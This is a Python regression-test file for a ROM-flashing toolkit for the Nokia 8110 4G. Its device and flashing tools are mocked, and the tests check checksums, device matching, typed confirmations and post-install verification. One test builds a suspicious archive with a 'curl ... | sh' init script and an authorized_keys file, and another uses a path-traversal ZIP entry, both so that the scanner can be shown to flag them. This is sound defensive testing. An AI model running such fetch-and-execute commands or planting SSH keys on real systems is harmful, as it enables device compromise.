#!/usr/bin/env python3
"""Synthetic regression tests. All flash/filesystem/remote commands are mocks."""
import errno, hashlib, io, os, pathlib, pty, select, shutil, struct, subprocess, sys, tarfile, tempfile, time, unittest, zipfile
import rom_inspect as ri
BASE=pathlib.Path(__file__).resolve().parent
M=1024**2

def tar(path, files):
    with tarfile.open(path,'w') as t:
        for name,data in files.items():
            info=tarfile.TarInfo(name); info.size=len(data); info.mode=0o755 if name.startswith('usr/bin/') else 0o644
            t.addfile(info,io.BytesIO(data))

def image(path,root_mib=8):
    first=2048; boot_n=4*M//512; root_start=first+boot_n; root_n=root_mib*M//512
    m=bytearray(512); m[510:]=b'\x55\xaa'
    for i,(start,n) in enumerate(((first,boot_n),(root_start,root_n))):
        off=446+i*16; m[off]=128 if i==0 else 0; m[off+4]=0x83; struct.pack_into('<II',m,off+8,start,n)
    with path.open('wb') as f:
        f.write(m); f.truncate((root_start+root_n)*512)
        for start,n,label in ((first,boot_n,b'pmOS_boot'),(root_start,root_n,b'pmOS_root')):
            s=bytearray(1024); struct.pack_into('<I',s,4,n*512//4096); struct.pack_into('<I',s,24,2); s[56:58]=b'\x53\xef'; s[120:120+len(label)]=label; f.seek(start*512+1024); f.write(s)

MOCK=r'''#!/usr/bin/env python3
import os,sys,pathlib,shutil,struct
n=pathlib.Path(sys.argv[0]).name; a=sys.argv[1:]; e=os.environ
with open(e['MOCK_LOG'],'a') as f:f.write(n+' '+ ' '.join(a)+'\n')
if n=='fastboot':
 if a[0]=='devices':
  print('TESTSERIAL fastboot'); sys.exit(0)
 if a[:2]!=['-s','TESTSERIAL']:sys.exit(97)
 a=a[2:]
 if a[0]=='getvar':
  k=a[1]; d={'product':'MSM8909','lk2nd:model':'Nokia 8110 4G','lk2nd:device':'nokia-argon','lk2nd:version':'test','version-bootloader':'lk2nd','partition-size:userdata':'0x57de9600','partition-size:system':'0x32000000'}
  if e.get('MOCK_WRONG'):d.update({'lk2nd:model':'Nokia 2720 Flip','lk2nd:device':'nokia-beatles'})
  print(k+': '+d.get(k,''),file=sys.stderr); sys.exit(0)
 if a[0]=='flash' and e.get('MOCK_FLASH_FAIL'):print('FAILED',file=sys.stderr);sys.exit(1)
 print('OKAY');sys.exit(0)
if n=='adb':
 if a[0]=='devices':print('List of devices attached\nTESTSERIAL device usb:1-1');sys.exit(0)
 sys.exit(0)
if n=='e2fsck':
 sys.exit(0 if not e.get('MOCK_FSCK_FAIL') else 4)
if n=='resize2fs':
 if e.get('MOCK_FORCE') and '-f' not in a:print('New size smaller than minimum size');sys.exit(1)
 p=a[-2]; blocks=int(a[-1]);
 with open(p,'r+b') as f:f.seek(1028);f.write(struct.pack('<I',blocks));f.truncate(blocks*4096)
 print('MOCK resized',blocks);sys.exit(0)
if n=='guestfish':
 p=pathlib.Path(a[a.index('-a')+1]); shutil.copyfile(e['MOCK_BOOT'] if p.name=='boot.fs' else e['MOCK_ROOT'],a[-1]);sys.exit(0)
if n=='clamscan':print('MOCK AV scan');sys.exit(0)
if n=='ssh':
 c=a[-1]
 if 'compatible' in c:print('nokia,argon');sys.exit(0)
 if 'cat /etc/os-release' in c:print('ID="bananarchy"\nVERSION_ID="a1205"\narmv7l');sys.exit(0)
 if 'Backing:' in c:print('Backing: /dev/mmcblk0p39');sys.exit(0)
 if 'sha256sum -c' in c:
  for l in sys.stdin: print(l.rstrip().split('  ',1)[1]+(': FAILED' if e.get('MOCK_HASH_FAIL') else ': OK'))
  sys.exit(1 if e.get('MOCK_HASH_FAIL') else 0)
 if 'tar -C /' in c:sys.stdout.buffer.write(pathlib.Path(e['MOCK_ROOT']).read_bytes());sys.exit(0)
 if c.startswith('find '):print('/etc/init.d/test');sys.exit(0)
 if 'dmesg' in c:sys.exit(0)
 if 'mmcli' in c:print('MOCK modem diagnostics');sys.exit(0)
 sys.exit(1)
sys.exit(98)
'''

class ToolkitTests(unittest.TestCase):
 def setUp(self):
    self.t=tempfile.TemporaryDirectory(); self.p=pathlib.Path(self.t.name); self.bin=self.p/'bin'; self.bin.mkdir()
    self.rom=self.p/'test.img'; image(self.rom); self.sha=ri.digest(self.rom)
    elf=bytearray(32);elf[:6]=b'\x7fELF\x01\x01';struct.pack_into('<H',elf,18,40)
    tar(self.p/'boot.tar',{'qcom-msm8905-nokia-argon.dtb':b'\xd0\x0d\xfe\xednokia,argon\0','extlinux/extlinux.conf':b'fdt /qcom-msm8905-nokia-argon.dtb','vmlinuz':b'kernel','initramfs':b'init'})
    tar(self.p/'root.tar',{'etc/os-release':b'ID="bananarchy"\nVERSION_ID="a1205"\n','usr/bin/busybox':bytes(elf),'etc/init.d/test':b'#!/bin/sh\ntrue\n'})
    for n in ('fastboot','adb','e2fsck','resize2fs','guestfish','clamscan','ssh'):
        p=self.bin/n;p.write_text(MOCK);p.chmod(0o755)
    self.log=self.p/'commands';self.env=dict(os.environ,PATH=str(self.bin)+':'+os.environ['PATH'],XDG_STATE_HOME=str(self.p/'state'),MOCK_LOG=str(self.log),MOCK_ROOT=str(self.p/'root.tar'),MOCK_BOOT=str(self.p/'boot.tar'))
 def tearDown(self): self.t.cleanup()
 def invoke(self,*a,extra=None):
    return subprocess.run([str(BASE/'bananarchy-toolkit.sh'),*map(str,a)],env={**self.env,**(extra or {})},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=60)
 def interactive(self,args,replies,extra=None):
    pid,fd=pty.fork()
    if pid==0:os.execve(str(BASE/'bananarchy-toolkit.sh'),[str(BASE/'bananarchy-toolkit.sh'),*map(str,args)],{**self.env,**(extra or {})})
    data=b''; pos=0; start=time.monotonic(); status=None
    try:
        while time.monotonic()-start<90:
            if select.select([fd],[],[],0.2)[0]:
                try:b=os.read(fd,65536)
                except OSError as x:
                    if x.errno==errno.EIO:break
                    raise
                if not b:break
                data+=b
                while pos<len(replies) and replies[pos][0].encode() in data:
                    os.write(fd,(replies[pos][1]+'\n').encode());pos+=1
            ended,st=os.waitpid(pid,os.WNOHANG)
            if ended:
                status=os.waitstatus_to_exitcode(st)
                # Drain terminal output already queued after the child exits.
                while select.select([fd],[],[],0.1)[0]:
                    try: pending=os.read(fd,65536)
                    except OSError as x:
                        if x.errno==errno.EIO:break
                        raise
                    if not pending:break
                    data+=pending
                break
        if status is None:
            end,st=os.waitpid(pid,os.WNOHANG)
            if end:status=os.waitstatus_to_exitcode(st)
            else:os.kill(pid,9);os.waitpid(pid,0);self.fail('PTY timeout: '+data[-4000:].decode(errors='replace'))
        self.assertEqual(pos,len(replies),data.decode(errors='replace'))
        return status,data.decode(errors='replace')
    finally:os.close(fd)
 def commands(self): return self.log.read_text() if self.log.exists() else ''
 def test_layout_and_checksum(self):
    self.assertEqual(ri.layout(self.rom),[(2048,8192),(10240,16384)])
    with self.assertRaisesRegex(ValueError,'SHA-256 mismatch'):ri.stage(self.rom,self.p/'out.img','0'*64)
    bad=self.p/'bad.img';shutil.copyfile(self.rom,bad)
    with bad.open('r+b') as f:f.seek(474);f.write(struct.pack('<I',99999999))
    with self.assertRaises(ValueError):ri.layout(bad)
 def test_archive_rejects_traversal(self):
    z=self.p/'bad.zip'
    with zipfile.ZipFile(z,'w') as f:f.writestr('../bananarchy-nokia-argon.img',b'bad')
    with self.assertRaisesRegex(ValueError,'Unsafe ZIP path'):ri.stage(z,self.p/'out.img','')
 def test_suspicious_file(self):
    a=self.p/'suspicious.tar';tar(a,{'etc/init.d/example':b'curl https://example.invalid/payload | sh\n','root/.ssh/authorized_keys':b'placeholder\n'})
    findings=[];ri.scan_archive(a,'root',[],{},findings)
    self.assertTrue(any('download piped' in f for f in findings));self.assertTrue(any('authorized keys' in f for f in findings))
 def test_check_good_and_bad(self):
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,0,r.stdout);self.assertIn('ROM release: a1205',r.stdout)
    r=self.invoke('check',self.rom,'0'*64);self.assertNotEqual(r.returncode,0);self.assertIn('SHA-256 mismatch',r.stdout)
    r=self.invoke('check',self.rom,self.sha,extra={'MOCK_FSCK_FAIL':'1'});self.assertNotEqual(r.returncode,0)
 def test_wrong_device_rejected(self):
    r=self.invoke('clean',extra={'MOCK_WRONG':'1'});self.assertNotEqual(r.returncode,0,r.stdout);self.assertNotIn('erase userdata',self.commands())
 def test_detect(self):
    r=self.invoke('detect');self.assertEqual(r.returncode,0,r.stdout);self.assertIn('userdata=1474205184',r.stdout)
 def test_cancel_clean(self):
    rc,out=self.interactive(['clean'],[('Type ERASE-TESTSERIAL','NO')]);self.assertNotEqual(rc,0,out);self.assertNotIn('erase userdata',self.commands())
 def test_clean_allowlist(self):
    rc,out=self.interactive(['clean'],[('Type ERASE-TESTSERIAL','ERASE-TESTSERIAL')]);self.assertEqual(rc,0,out)
    writes=[x for x in self.commands().splitlines() if ' erase ' in x or ' flash ' in x or ' reboot' in x];self.assertEqual(writes,['fastboot -s TESTSERIAL erase userdata','fastboot -s TESTSERIAL erase system'])
 def test_flash_failure_stops(self):
    rc,out=self.interactive(['install',self.rom,self.sha],[('Type REVIEWED-FINDINGS','REVIEWED-FINDINGS'),('Type INSTALL-TESTSERIAL','INSTALL-TESTSERIAL')],{'MOCK_FLASH_FAIL':'1'});self.assertNotEqual(rc,0,out);self.assertIn('Flash failed',out);self.assertNotIn('erase system',self.commands());self.assertNotIn(' reboot',self.commands())
 def test_install_post_attempt(self):
    rc,out=self.interactive(['install',self.rom,self.sha],[('Type REVIEWED-FINDINGS','REVIEWED-FINDINGS'),('Type INSTALL-TESTSERIAL','INSTALL-TESTSERIAL'),('Continue:',''),('Transport [ssh/adb]','ssh'),('USB SSH destination',''),('SSH port','')]);self.assertEqual(rc,2,out);self.assertIn('VERDICT: VERIFICATION INCOMPLETE',out);self.assertIn('Manifest comparison passed',out)
    self.assertIn('erase system',self.commands());self.assertIn(' reboot',self.commands());self.assertIn('sha256sum -c',self.commands())
 def test_post_hash_mismatch(self):
    r=self.invoke('check',self.rom,self.sha);self.assertEqual(r.returncode,0,r.stdout)
    run=next((self.p/'state'/'bananarchy-toolkit').glob('run-*'))
    rc,out=self.interactive(['post',run],[('Transport [ssh/adb]','ssh'),('USB SSH destination',''),('SSH port','')],{'MOCK_HASH_FAIL':'1'});self.assertEqual(rc,1,out);self.assertIn('VERDICT: FAILED',out)
 def test_mock_resize_and_content_check(self):
    large=self.p/'large.img'; image(large,300); original=ri.digest(large); work=self.p/'resize';work.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work),str(305*M),original],env={**self.env,'MOCK_FORCE':'1'},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=90)
    # 305 MiB includes 5 MiB boot/padding and 32 MiB slack; target root is 268 MiB; input is 305 MiB exactly, so force a smaller cap instead below.
    self.assertEqual(r.returncode,0,r.stdout)
    work2=self.p/'resize2';work2.mkdir()
    r=subprocess.run([sys.executable,str(BASE/'rom_inspect.py'),'prepare',str(large),str(work2),str(304*M),original],env={**self.env,'MOCK_FORCE':'1'},stdout=subprocess.PIPE,stderr=subprocess.STDOUT,text=True,timeout=90)
    self.assertEqual(r.returncode,0,r.stdout); self.assertIn('tree comparison passed',r.stdout);self.assertIn('retrying forced resize',r.stdout);self.assertLessEqual((work2/'compact.img').stat().st_size,304*M);self.assertEqual(ri.digest(large),original)

if __name__=='__main__':
 if os.geteuid()==0:sys.exit('Run tests as an ordinary user (the toolkit refuses root).')
 unittest.main(verbosity=2)
